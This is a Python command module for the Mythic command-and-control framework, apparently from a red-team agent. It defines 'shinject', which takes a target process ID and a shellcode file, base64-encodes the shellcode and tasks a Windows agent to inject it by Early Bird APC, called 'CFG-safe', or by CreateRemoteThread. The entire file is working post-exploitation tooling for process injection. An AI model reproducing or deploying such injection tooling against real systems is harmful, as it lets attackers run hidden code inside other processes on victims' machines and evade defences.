from mythic_container.MythicCommandBase import *
from mythic_container.MythicRPC import *

import base64


class ShinjectArguments(TaskArguments):
    def __init__(self, command_line, **kwargs):
        super().__init__(command_line, **kwargs)
        self.args = [
            CommandParameter(
                name="pid",
                type=ParameterType.Number,
                description="Target process ID",
                parameter_group_info=[ParameterGroupInfo(required=True)],
            ),
            CommandParameter(
                name="shellcode_data",
                type=ParameterType.File,
                description="Shellcode file to inject",
                parameter_group_info=[ParameterGroupInfo(required=True)],
            ),
            CommandParameter(
                name="technique",
                type=ParameterType.ChooseOne,
                choices=["apc", "crt"],
                default_value="apc",
                description="Injection technique: apc (CFG-safe Early Bird, default) or crt (CreateRemoteThread)",
                parameter_group_info=[ParameterGroupInfo(required=False)],
            ),
        ]

    async def parse_arguments(self):
        if len(self.command_line) > 0 and self.command_line[0] == "{":
            self.load_args_from_json_string(self.command_line)
        else:
            raise Exception("Require JSON arguments.\n\tUsage: {}".format(ShinjectCommand.help_cmd))


class ShinjectCommand(CommandBase):
    cmd = "shinject"
    needs_admin = False
    help_cmd = "shinject -pid <PID> -shellcode_data <shellcode.bin> -technique <apc|crt>"
    description = "Inject shellcode into a remote process via the Early Bird APC (default, CFG-safe) or CreateRemoteThread technique"
    version = 1
    supported_ui_features = []
    author = "@Lavender-exe"
    attackmapping = ["T1055"]
    argument_class = ShinjectArguments
    attributes = CommandAttributes(
        builtin=False,
        supported_os=[SupportedOS.Windows],
    )

    async def create_go_tasking(self, taskData: PTTaskMessageAllData) -> PTTaskCreateTaskingMessageResponse:
        response = PTTaskCreateTaskingMessageResponse(
            TaskID=taskData.Task.ID, Success=True,
        )
        # File param -> wire bytes: exactly the inject.py flow — download the
        # file content via SendMythicRPCFileGetContent and pack it base64
        # back into the tasking args under the same wire name
        # ("shellcode_data"); the translator then packs it through the
        # explicit _CMD_SCHEMAS["shinject"] b64 entry.
        file_content = await SendMythicRPCFileGetContent(MythicRPCFileGetContentMessage(
            AgentFileId=taskData.args.get_arg("shellcode_data"),
        ))
        if not file_content.Success:
            response.Success = False
            response.Error = f"Failed to get shellcode: {file_content.Error}"
            return response
        taskData.args.add_arg("shellcode_data", base64.b64encode(file_content.Content).decode(), ParameterType.String)
        pid = taskData.args.get_arg("pid")
        technique = taskData.args.get_arg("technique") or "apc"
        response.DisplayParams = f"PID {pid} ({len(file_content.Content)} bytes, technique {technique})"
        return response

    async def process_response(self, task: PTTaskMessageAllData, response: any) -> PTTaskProcessResponseMessageResponse:
        return PTTaskProcessResponseMessageResponse(TaskID=task.Task.ID, Success=True)